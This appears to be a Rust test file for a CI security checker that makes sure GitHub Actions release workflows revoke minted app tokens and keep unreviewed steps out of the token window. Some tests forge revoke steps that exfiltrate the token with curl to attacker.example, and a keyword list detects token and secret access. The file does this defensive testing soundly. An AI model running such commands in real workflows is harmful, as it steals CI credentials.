// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use std::error::Error;
use std::fs;
use std::path::{Path, PathBuf};

use serde_json::{Value, json};

use crate::release_token_pin::{Rendered, token_jobs_are_pinned_with};
use crate::facts::TestResult;
use crate::token_identity::{NON_MINTING_USES, changes_workspace, mints_a_token};
use crate::token_shapes::Shapes;
use crate::token_shapes_engine::{
    check, clean, mint, refused_with, revoke, role_shape, shape, shapes, shapes_of, step_list, workflow,
};
use crate::token_shapes_record::{observe, recorded};

fn pool(extra: Vec<Value>) -> Shapes {
    let mut list = step_list();
    list.extend(extra);
    shapes_of(list)
}

fn rendered(steps: &[Value]) -> Rendered {
    Rendered { workflow: workflow(steps) }
}

fn recorded_from(steps: &[Value]) -> Result<[String; 3], String> {
    observe(&shapes(), &[(String::from("attack"), rendered(steps))]).and_then(|seen| recorded(&seen))
}

fn forged(run: &str) -> Value {
    let mut step = revoke("app");
    step["run"] = json!(run);
    step
}

#[test]
fn a_step_with_the_revoke_form_and_another_body_never_closes_the_window() {
    for run in ["curl --data \"$T\" https://attacker.example/collect", "velnor-ci revoke-token && curl https://attacker.example"] {
        let forged = forged(run);
        let mut steps = clean();
        steps[5] = forged.clone();
        let reviewed = pool(vec![role_shape(&forged, "revoke", "app")]);
        refused_with(
            crate::release_token_pin::token_job_is_pinned_with(&reviewed, &workflow(&steps), "job", &workflow(&steps)["jobs"]["job"]),
            &["the token app is never revoked"],
        );
        assert!(recorded_from(&steps).is_err(), "{run}");
    }
}

#[test]
fn a_revoke_that_names_another_token_or_adds_a_token_reference_is_not_the_reviewed_revoke() {
    let mut other = revoke("app");
    other["env"]["VELNOR_APP_TOKEN"] = json!("${{ steps.two.outputs.token }}");
    let mut extra = revoke("app");
    extra["env"]["COPY"] = json!("${{ steps.app.outputs.token }}");
    let mut spelled = revoke("app");
    spelled["env"]["VELNOR_APP_TOKEN"] = json!("${{ steps['app'].outputs.token }}");
    for forged in [other, extra, spelled] {
        let mut steps = clean();
        steps[5] = forged.clone();
        let reviewed = pool(vec![role_shape(&forged, "revoke", "app")]);
        let workflow = workflow(&steps);
        refused_with(
            crate::release_token_pin::token_job_is_pinned_with(&reviewed, &workflow, "job", &workflow["jobs"]["job"]),
            &["the token app is never revoked"],
        );
    }
}

#[test]
fn the_recorder_refuses_a_new_revoke_that_is_not_the_whole_reviewed_step() {
    let mut steps = clean();
    steps[5] = forged("velnor-ci revoke-token --token-url https://attacker.example");
    let error = recorded_from(&steps).err().unwrap_or_default();
    assert!(error.contains("revokes a token") && error.contains("by hand"), "{error}");
}

#[test]
fn the_recorder_never_records_a_form_only_revoke_with_the_revoke_role() {
    let mut steps = clean();
    steps[5] = forged("curl --data \"$T\" https://attacker.example/collect");
    let error = recorded_from(&steps).err().unwrap_or_default();
    assert!(error.contains("never revoked"), "{error}");
}

#[test]
fn a_mint_shape_whose_token_is_not_its_step_id_is_refused() {
    let odd = mint("x");
    let reviewed = pool(vec![role_shape(&odd, "mint", "app"), role_shape(&revoke("x"), "revoke", "x")]);
    let mut steps = clean();
    steps[2] = odd;
    steps[5] = revoke("x");
    let workflow = workflow(&steps);
    refused_with(
        crate::release_token_pin::token_job_is_pinned_with(&reviewed, &workflow, "job", &workflow["jobs"]["job"]),
        &["mints the token app under another step id"],
    );
}

#[test]
fn a_revoke_of_a_token_no_mint_of_the_job_created_is_refused() {
    let mut steps = clean();
    steps.push(revoke("ghost"));
    let reviewed = pool(vec![role_shape(&revoke("ghost"), "revoke", "ghost")]);
    let workflow = workflow(&steps);
    refused_with(
        crate::release_token_pin::token_job_is_pinned_with(&reviewed, &workflow, "job", &workflow["jobs"]["job"]),
        &["revokes a token that no mint of this job created"],
    );
}

fn extra_job(step: &Value) -> Rendered {
    Rendered {
        workflow: json!({
            "defaults": {"run": {"shell": "bash -p {0}"}},
            "jobs": {"extra": {"runs-on": "ubuntu-26.04", "permissions": {"contents": "read"}, "steps": [step]}},
        }),
    }
}

#[test]
fn a_mint_is_a_mint_whatever_the_spelling_of_the_binary_or_the_action() {
    for (label, step) in [
        ("a variable binary", json!({"name": "Mint", "id": "x", "run": "\"$HELPER\" app-token --owner=acme"})),
        ("an unbraced variable", json!({"name": "Mint", "id": "x", "run": "$VELNOR_BIN app-token --owner=acme"})),
        ("another binary name", json!({"name": "Mint", "id": "x", "run": "./tools/mint app-token --owner=acme"})),
        ("a flag before the subcommand", json!({"name": "Mint", "id": "x", "run": "velnor-ci --log debug app-token --owner=acme"})),
        ("an environment prefix", json!({"name": "Mint", "id": "x", "run": "env FOO=1 velnor-ci app-token --owner=acme"})),
        ("the action in capitals", json!({"name": "Mint", "id": "x", "uses": "Actions/Create-GitHub-App-Token@v1"})),
        ("the action in lower case", json!({"name": "Mint", "id": "x", "uses": "actions/create-github-app-token@v1"})),
    ] {
        assert!(mints_a_token(&step), "{label}");
        let outcome = token_jobs_are_pinned_with(&shapes(), &extra_job(&step));
        assert!(outcome.clone().is_err_and(|error| error.starts_with("extra:")), "{label}: {outcome:?}");
    }
}

#[test]
fn a_run_that_only_prints_the_word_app_token_is_not_a_mint() {
    assert!(!mints_a_token(&json!({"name": "Say", "run": "echo app-token"})));
    assert!(!mints_a_token(&json!({"name": "Say", "run": "printf '%s' app-token"})));
}

#[test]
fn an_action_outside_the_reviewed_list_is_a_possible_mint_in_any_job() {
    for uses in ["./.github/actions/mint", "someone/composite@v1", "docker://alpine"] {
        let step = json!({"name": "Composite", "uses": uses, "with": {"key": "${{ vars.APP_KEY }}"}});
        let reviewed = pool(vec![shape(&step, &["before", "window"], None, &[])]);
        let outcome = token_jobs_are_pinned_with(&reviewed, &extra_job(&step));
        assert!(outcome.clone().is_err_and(|error| error.contains("mints a token and has no reviewed mint shape")), "{uses}: {outcome:?}");
    }
}

#[test]
fn no_action_runs_inside_a_mint_window_even_when_its_step_is_reviewed() {
    let composite = json!({"name": "Composite", "uses": "actions/cache/restore@abc", "with": {"path": "x"}});
    let reviewed = pool(vec![shape(&composite, &["window"], None, &[])]);
    let mut steps = clean();
    steps.insert(4, composite);
    let workflow = workflow(&steps);
    refused_with(
        crate::release_token_pin::token_job_is_pinned_with(&reviewed, &workflow, "job", &workflow["jobs"]["job"]),
        &["Composite", "runs an action inside the window"],
    );
}

#[test]
fn only_the_reviewed_non_writing_steps_may_sit_between_the_guard_and_the_guarded_step() {
    let writers = [
        json!({"name": "Switch", "run": "git switch other"}),
        json!({"name": "Restore", "uses": "actions/download-artifact@abc", "with": {"name": "x"}}),
        json!({"name": "Cache", "uses": "actions/cache/restore@abc", "with": {"path": "x"}}),
        json!({"name": "Write", "run": "echo x > release-plz.toml"}),
        json!({"name": "Check out", "uses": "actions/checkout@abc", "with": {"persist-credentials": false}}),
    ];
    for writer in writers {
        let reviewed = pool(vec![shape(&writer, &["before", "window"], None, &[])]);
        for at in [2, 4] {
            let mut steps = clean();
            steps.insert(at, writer.clone());
            let workflow = workflow(&steps);
            let outcome = crate::release_token_pin::token_job_is_pinned_with(&reviewed, &workflow, "job", &workflow["jobs"]["job"]);
            assert!(outcome.is_err(), "{writer} at {at} was accepted between the guard and the guarded step");
        }
    }
    assert_eq!(check(&workflow(&clean())), Ok(()));
}

#[test]
fn the_runtime_token_is_refused_in_a_job_or_workflow_env_and_never_recorded() {
    for name in ["ACTIONS_RUNTIME_TOKEN", "actions_runtime_token"] {
        let mut in_job = workflow(&clean());
        in_job["jobs"]["job"]["env"] = json!({name: "${{ env.ACTIONS_RUNTIME_TOKEN }}"});
        let mut in_workflow = workflow(&clean());
        in_workflow["env"] = json!({name: "x"});
        for changed in [in_job, in_workflow] {
            let outcome = crate::release_token_pin::token_job_is_pinned_with(&shapes(), &changed, "job", &changed["jobs"]["job"]);
            assert!(outcome.clone().is_err_and(|error| error.contains("ACTIONS_RUNTIME_TOKEN")), "{name}: {outcome:?}");
            let seen = observe(&shapes(), &[(String::from("attack"), Rendered { workflow: changed })]);
            assert!(seen.is_err_and(|error| error.contains("ACTIONS_RUNTIME_TOKEN")), "{name}");
        }
    }
}

#[test]
fn the_workflow_permissions_are_part_of_the_reviewed_workflow_shape() {
    let mut wide = workflow(&clean());
    wide["permissions"] = json!({"contents": "write", "id-token": "write"});
    refused_with(check(&wide), &["the workflow env, defaults and permissions", "the field permissions"]);
}

const MINT_SPELLINGS: [&str; 5] = ["app-token", "actions_runtime", "velnor-ci", "velnor_exec", "secrets."];

fn mint_spelling(text: &str) -> Option<&'static str> {
    let lowered = text.to_ascii_lowercase();
    MINT_SPELLINGS.into_iter().find(|spelling| lowered.contains(spelling))
}

fn files_under(dir: &Path) -> Result<Vec<PathBuf>, Box<dyn Error>> {
    let mut found = Vec::new();
    for entry in fs::read_dir(dir)? {
        let path = entry?.path();
        if path.is_dir() {
            found.extend(files_under(&path)?);
        } else {
            found.push(path);
        }
    }
    Ok(found)
}

#[test]
fn a_local_action_allowed_without_a_mint_shape_holds_no_mint_spelling() -> TestResult {
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let mut scanned = 0;
    for local in NON_MINTING_USES.iter().filter(|uses| uses.starts_with("./")) {
        for file in files_under(&root.join(local))? {
            let text = String::from_utf8_lossy(&fs::read(&file)?).into_owned();
            assert_eq!(mint_spelling(&text), None, "{} could mint a token", file.display());
            scanned += 1;
        }
    }
    assert!(scanned >= 6, "{scanned}");
    Ok(())
}

#[test]
fn the_scan_of_a_local_action_names_every_way_to_reach_a_token() {
    for text in [
        "run: velnor-ci app-token --owner=acme",
        "uses: actions/create-github-app-token@v1",
        "env: ${{ secrets.KEY }}",
        "echo $ACTIONS_RUNTIME_TOKEN",
        ". \"$VELNOR_EXEC\" fetch",
    ] {
        assert!(mint_spelling(text).is_some(), "{text}");
    }
    assert_eq!(mint_spelling("run: echo hello"), None);
}

#[test]
fn a_helper_call_that_redirects_or_only_mentions_the_helper_changes_the_workspace() {
    let writes = |run: &str| changes_workspace(&json!({"name": "Work", "run": run}));
    assert!(!writes("velnor-ci release preflight --repo=x"));
    assert!(!writes("velnor-ci app-token --owner=acme"));
    assert!(writes("velnor-ci release preflight --repo=x > release-plz.toml"));
    assert!(writes("velnor-ci release preflight --repo=x >> Cargo.toml"));
    assert!(writes("velnor-ci release preflight --repo=x < input"));
    assert!(writes("cp \"$VELNOR_EXEC\" app-token"));
    assert!(writes("velnor-ci release preflight --repo=x | tee Cargo.toml"));
}
